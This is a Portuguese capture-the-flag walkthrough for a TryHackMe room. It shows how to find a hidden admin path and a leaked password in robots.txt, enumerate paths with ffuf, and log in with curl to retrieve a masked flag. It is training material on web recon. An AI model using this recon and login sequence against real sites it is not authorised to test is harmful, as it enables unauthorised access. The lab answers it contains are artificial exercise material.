# Hidden Deep Into my Heart

Na sala [Hidden Deep Into my Heart](https://tryhackme.com/room/lafb2026e9), a aplicação Cupid's Vault oculta a área administrativa em um caminho que aparece no arquivo público `robots.txt`. Um comentário no mesmo arquivo revela a senha do cofre.

Inicie a **Lab Machine** e use uma Kali conectada à VPN do TryHackMe ou a AttackBox. Substitua o endereço abaixo pelo IP da sua instância:

```bash
export TARGET='IP_DA_LAB_MACHINE'
curl -I "http://$TARGET:5000/"
curl "http://$TARGET:5000/robots.txt"
```

O arquivo informa `Disallow: /cupids_secret_vault/*` e traz o comentário `# cupid_arrow_2026!!!`. A regra `Disallow` não protege o caminho: ela apenas recomenda aos robôs de busca que não o indexem. O comentário também fica disponível a qualquer visitante.

## 1. Encontrar o formulário administrativo

Consulte o diretório citado e verifique a página de administrador:

```bash
curl -i "http://$TARGET:5000/cupids_secret_vault/"
curl -i "http://$TARGET:5000/cupids_secret_vault/administrator"
```

A primeira página afirma que ainda há algo a descobrir. A segunda mostra um formulário com os campos `username` e `password`. Se estiver investigando sem conhecer o nome da subpágina, uma enumeração de caminhos sob `/cupids_secret_vault/` também encontra `administrator`:

```bash
ffuf -u "http://$TARGET:5000/cupids_secret_vault/FUZZ" \
  -w /usr/share/wordlists/dirb/common.txt -mc 200,301,302,401,403
```

## 2. Usar a credencial exposta

Teste o nome de usuário `admin` com o valor do comentário do `robots.txt` no formulário. A requisição equivalente é:

```bash
curl -s -X POST "http://$TARGET:5000/cupids_secret_vault/administrator" \
  --data-urlencode 'username=admin' \
  --data-urlencode 'password=cupid_arrow_2026!!!'
```

Na resposta, o painel mostra **Welcome, Cupid!** e a flag. Envie a flag no campo da tarefa da sala.

## Perguntas e respostas mascaradas

| Tarefa | # | Pergunta | Resposta mascarada |
| --- | --- | --- | --- |
| 1 | 1 | What is the flag? | `THM{l0v...}` |

## Arquivos auxiliares

Este guia não exige arquivos auxiliares do repositório.
